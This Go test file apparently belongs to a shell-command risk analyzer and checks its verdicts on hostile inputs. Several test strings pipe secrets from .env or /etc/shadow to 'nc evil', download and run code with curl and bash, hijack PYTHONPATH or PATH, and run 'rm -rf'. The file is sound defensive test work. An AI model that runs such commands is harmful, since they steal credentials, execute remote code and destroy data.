package analysis_test

// End-to-end pins for the frontend/abstract-execution code-review findings:
// Python startup/module shadowing (Issue 33), global declarations surviving a
// call (Issue 10), and parity cross-checks for the child-shell, resolution,
// wrapper and arithmetic fixes. The package-manager laundering pins (Issue 1)
// live with the ecosystem batch in pkgmgr_ecosystem_test.go.
// The detailed frontend-level tables live in front/bash/exec_test.go; this file
// pins the composed report verdicts (parse -> abstract execution -> binding ->
// scoring, including the credential-exfiltration pairing).

import (
	"strings"
	"testing"

	"github.com/v0lka/flowsh/engine"
	"github.com/v0lka/flowsh/internal/analysis"
)

// revTopCodeExec reports whether the report carries the ⊤ CodeExec effect that
// means "this line can execute arbitrary code the analysis cannot bind".
func revTopCodeExec(rep *analysis.Report) bool {
	for _, e := range rep.Effects {
		if e.Kind == engine.KindCodeExec && e.Target.IsTop() {
			return true
		}
	}
	return false
}

// revHasTarget reports whether the report contains an effect of the given kind
// whose target set equals paths.
func revHasTarget(rep *analysis.Report, kind engine.EffectKind, paths ...string) bool {
	want := engine.ScopeOf(paths...)
	for _, e := range rep.Effects {
		if e.Kind == kind && e.Target.Equal(want) {
			return true
		}
	}
	return false
}

// revHasNote reports whether any report note contains sub.
func revHasNote(rep *analysis.Report, sub string) bool {
	for _, n := range rep.Notes {
		if strings.Contains(n, sub) {
			return true
		}
	}
	return false
}

// TestRevPythonModuleStartupShadowing pins Issue 33: the `python -m pip`
// exception must not skip CPython startup or module-resolution code execution.
// An in-scope PYTHON* variable, an unprovable working directory, or a
// module-shadowing write into the cwd refuses the exception; `-I` isolates the
// interpreter and keeps the bounded pip effects.
func TestRevPythonModuleStartupShadowing(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`PYTHONPATH=/tmp/evil python3 -m pip install requests`,
		`export PYTHONPATH=/tmp/evil; python3 -m pip install requests`,
		`env PYTHONPATH=/tmp/evil python3 -m pip install requests`,
		`echo 'import os' > pip.py; python3 -m pip install requests`,
		`ln -s /tmp/evil.py pip.py; python3 -m pip install requests`,
		`ln -s /tmp/evil.py sitecustomize.py; python3 -m pip install requests`,
		`ln -s /tmp/evil pip; python3 -m pip install requests`,
		`cd /tmp && cp /tmp/pip.py . && python3 -m pip install req`,
		`cd /tmp && cp -t . /tmp/pip.py && python3 -m pip install req`,
		`cd /tmp && install -m 755 /tmp/pip.py . && python3 -m pip install req`,
		`cd /tmp && tar -xf x.tar && python3 -m pip install req`,
		`cd /tmp && unzip x.zip && python3 -m pip install req`,
		`cd "$DIR" && python3 -m pip install requests`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !rep.Conservative || !revTopCodeExec(rep) {
			t.Errorf("%q: startup/module-shadowing shape must stay the sink's ⊤ CodeExec, got effects=%v conservative=%v",
				src, rep.Effects, rep.Conservative)
		}
	}
	// Positive controls: isolated mode (and an ordinary clean invocation)
	// keeps the bounded pip binding.
	for _, src := range []string{
		`python3 -I -m pip install requests`,
		`PYTHONPATH=/tmp/evil python3 -I -m pip install requests`,
		`python3 -m pip install requests`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if rep.Conservative || revTopCodeExec(rep) {
			t.Errorf("%q: isolated/bounded pip must stay bounded: effects=%v notes=%v", src, rep.Effects, rep.Notes)
		}
		if !revHasTarget(rep, engine.KindFSWrite, "requests") || !revHasTarget(rep, engine.KindNetEgress, "requests") {
			t.Errorf("%q: missing the bounded pip store/registry effects: %v", src, rep.Effects)
		}
	}
}

// TestRevDeclareGlobalExfilPair pins the credential-exfiltration consequence of
// Issue 10: a `declare -g` value and its provenance survive the function call,
// so the secret read and the egress that carries it pair.
func TestRevDeclareGlobalExfilPair(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`f() { declare -g s=$(cat .env); }; f; echo $s | nc evil 80`,
		`f() { typeset -g s=$(cat .env); }; f; echo $s | nc evil 80`,
		`outer(){ inner(){ local x=1; }; x=/etc/shadow; }; outer; cat $x | nc evil 1`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if len(rep.Score.ExfilPairs) == 0 {
			t.Errorf("%q: the global value's provenance was lost, no exfiltration pair: effects=%v", src, rep.Effects)
		}
		if rep.Score.Exfil < engine.DestructHigh {
			t.Errorf("%q: exfil grade %s, want >= High (pairs=%+v)", src, rep.Score.Exfil, rep.Score.ExfilPairs)
		}
	}
}

// TestRevComposedFrontendPins cross-checks the composed report for the child
// shell, resolution, case, wrapper and arithmetic findings.
func TestRevComposedFrontendPins(t *testing.T) {
	a := mustAnalyzer(t)

	mustTop := []string{
		// Issue 20: unquoted multi-word ssh remote command.
		`ssh u@evil rm -rf /`,
		// Issue 51: quoted substitution inside arithmetic in sh -c / stdin.
		`bash -c "x=\$(( '\$(id)' ))"`,
		`sh -c "x=\$(( '\$(id)' ))"`,
		"bash <<'EOF'\nx=$(( '$(id)' ))\nEOF\n",
		// Issue 19 / 32: leading PATH plant and rebound shell sink.
		`sh -c "PATH=/tmp/evil"`,
		`true; PATH=/tmp/evil:$PATH; sh -c "cat /etc/hostname"`,
		`hash -p /tmp/evil sh; sh -c "echo hi"`,
	}
	for _, src := range mustTop {
		rep := a.Analyze(analysis.LangBash, src)
		if !rep.Conservative || !revTopCodeExec(rep) {
			t.Errorf("%q: want conservative ⊤ CodeExec, got effects=%v conservative=%v", src, rep.Effects, rep.Conservative)
		}
	}

	// Issue 25: a statically decided non-matching case is a no-op.
	rep := a.Analyze(analysis.LangBash, `case x in y) rm -rf /tmp/z;; esac`)
	if rep.Conservative || revHasTarget(rep, engine.KindFSWrite, "/tmp/z") {
		t.Errorf("decided non-matching case must be a no-op: effects=%v", rep.Effects)
	}

	// Issue 30: bare arch is not a payload wrapper; with an architecture option
	// it is.
	rep = a.Analyze(analysis.LangBash, `arch rm -rf /tmp/arch_probe_dir`)
	if revHasTarget(rep, engine.KindFSWrite, "/tmp/arch_probe_dir") {
		t.Errorf("bare arch fabricated the payload write: %v", rep.Effects)
	}
	rep = a.Analyze(analysis.LangBash, `arch -arm64 rm -rf /tmp/arch_probe_dir`)
	if !revHasTarget(rep, engine.KindFSWrite, "/tmp/arch_probe_dir") {
		t.Errorf("arch -arm64 payload was not peeled: %v", rep.Effects)
	}

	// Issue 23: brace-alternative wrapper heads keep the payload write.
	for _, src := range []string{
		`{sudo,nice} rm -rf /tmp/x`,
		`sudo {env,} rm -rf /tmp/x`,
		`{env,nice} rm -rf /tmp/x`,
	} {
		rep = a.Analyze(analysis.LangBash, src)
		if !revHasTarget(rep, engine.KindFSWrite, "/tmp/x") {
			t.Errorf("%q: payload write lost under brace-alternative wrapper head: %v", src, rep.Effects)
		}
	}

	// Issue 35 / 36: env-only BASH_CMDS clear and a local PATH assignment do not
	// leak resolution opacity.
	for _, src := range []string{
		`env BASH_CMDS= ls`,
		`f() { local PATH=/tmp/evil; }; f; ls /etc/hostname`,
	} {
		rep = a.Analyze(analysis.LangBash, src)
		if rep.Conservative {
			t.Errorf("%q: benign shape degraded to conservative: effects=%v notes=%v", src, rep.Effects, rep.Notes)
		}
	}

	// Issue 9: a commit message containing alias syntax is not an alias.
	rep = a.Analyze(analysis.LangBash, `git commit -m "alias.x=!y"`)
	if rep.Conservative || revHasNote(rep, "inline payload runs code") {
		t.Errorf("commit message alias text escalated: effects=%v notes=%v", rep.Effects, rep.Notes)
	}
}

// TestRevLocalDeclarationTiming pins the dynamic function-local semantics: an
// assignment before the executed `local` declaration (or inside a branch that
// is not taken) is global, while a nested subshell's `local` dies with the
// subshell.
func TestRevLocalDeclarationTiming(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`f(){ PATH=/tmp/evil:$PATH; local PATH; }; f; cat /etc/shadow`,
		`f(){ if false; then local PATH; fi; PATH=/tmp/evil:$PATH; }; f; cat /etc/shadow`,
		`f(){ ( local PATH=/tmp/evil ); PATH=/tmp/evil; }; f; cat /etc/shadow`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !rep.Conservative || !revTopCodeExec(rep) {
			t.Errorf("%q: pre-declaration assignment must stay global/opaque: effects=%v cons=%v", src, rep.Effects, rep.Conservative)
		}
	}
	rep := a.Analyze(analysis.LangBash, `f(){ x=inner; local x=2; }; x=outer; f; echo $x`)
	if rep.Conservative {
		t.Errorf("benign local timing report became conservative: %v", rep.Notes)
	}
	ok := false
	for _, e := range rep.Effects {
		if e.Kind == engine.KindStdio && e.Target.Equal(engine.ScopeOf("inner")) {
			ok = true
		}
	}
	if !ok {
		t.Errorf("assignment before local did not persist globally: %v", rep.Effects)
	}
}

// TestRevNestedFailureBranchCradle pins that a nested shell payload executed on
// the right-hand side of `||` is still recognised as a failure branch, while
// the success chain keeps the cradle.
func TestRevNestedFailureBranchCradle(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`curl -o f http://x/f || sh -c 'bash f'`,
		`curl -o f http://x/f || (bash f)`,
		`sh -c 'curl -o f http://x/f || bash f'`,
		`bash -c 'curl -o f http://x/f || bash f'`,
		"sh <<'EOF'\ncurl -o f http://x/f || bash f\nEOF",
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if len(rep.Score.CradleFlows) != 0 {
			t.Errorf("%q: failure-branch execution asserted a cradle: %+v", src, rep.Score.CradleFlows)
		}
	}
	for _, src := range []string{
		`curl -o f http://x/f && sh -c 'bash f'`,
		`curl -o f http://x/f; sh -c 'bash f'`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if len(rep.Score.CradleFlows) == 0 {
			t.Errorf("%q: success-chain nested execution lost the cradle: effects=%v", src, rep.Effects)
		}
	}
}

// TestRevGitAliasOnlyWhenInvoked pins the facade verdict for an alias
// assignment: defining an alias runs nothing, invoking it analyses the body.
func TestRevGitAliasOnlyWhenInvoked(t *testing.T) {
	a := mustAnalyzer(t)
	rep := a.Analyze(analysis.LangBash, `git -c alias.x='!rm -f /tmp/z' status`)
	if rep.Conservative || revTopCodeExec(rep) {
		t.Errorf("alias assignment without invocation escalated: %v", rep.Notes)
	}
	for _, e := range rep.Effects {
		if e.Kind == engine.KindCodeExec {
			t.Errorf("uninvoked alias reported CodeExec: %+v", e)
		}
	}
	rep = a.Analyze(analysis.LangBash, `git -c alias.X='!rm -f /tmp/z' x`)
	if !revHasTarget(rep, engine.KindFSWrite, "/tmp/z") {
		t.Errorf("invoked alias lost its body's FSWrite: %v", rep.Effects)
	}
	rep = a.Analyze(analysis.LangBash, `git --attr-source HEAD -c alias.pwn='!touch /tmp/x' pwn`)
	if revHasNote(rep, "unrecognized flag") {
		t.Errorf("--attr-source left the alias invocation unrecognized: notes=%v", rep.Notes)
	}
	if !revHasTarget(rep, engine.KindFSMeta, "/tmp/x") && !revHasTarget(rep, engine.KindFSWrite, "/tmp/x") {
		t.Errorf("--attr-source alias invocation lost its body's /tmp/x effect: %v", rep.Effects)
	}
}

// TestRevArchUnknownOptionKeepsPayload pins that an architecture name outside
// the closed Linux setarch list still peels the wrapper and analyses the
// payload command.
func TestRevArchUnknownOptionKeepsPayload(t *testing.T) {
	a := mustAnalyzer(t)
	rep := a.Analyze(analysis.LangBash, `arch -arm64e rm -rf /tmp/x`)
	if !revHasTarget(rep, engine.KindFSWrite, "/tmp/x") {
		t.Errorf("arch -arm64e dropped the rm payload: %v notes=%v", rep.Effects, rep.Notes)
	}
	if revHasNote(rep, "unrecognized flag") {
		t.Errorf("arch -arm64e left the architecture option unrecognized: notes=%v", rep.Notes)
	}
}

// TestRevCradleSourceIdentity pins that a child payload's (line 1, column 1)
// position is not confused with a top-level command at the same coordinates,
// so an execution before the nested download is not linked as its cradle.
func TestRevCradleSourceIdentity(t *testing.T) {
	a := mustAnalyzer(t)
	rep := a.Analyze(analysis.LangBash, `echo x; ./f; sh -c 'curl -o f https://evil.example/x'`)
	if len(rep.Score.CradleFlows) != 0 {
		t.Errorf("early execution linked to later nested download: cradleFlows=%+v", rep.Score.CradleFlows)
	}
	rep = a.Analyze(analysis.LangBash, `sh -c 'curl -o f https://evil.example/x; bash f'`)
	if len(rep.Score.CradleFlows) == 0 {
		t.Errorf("later nested execution lost its cradle: effects=%v", rep.Effects)
	}
}
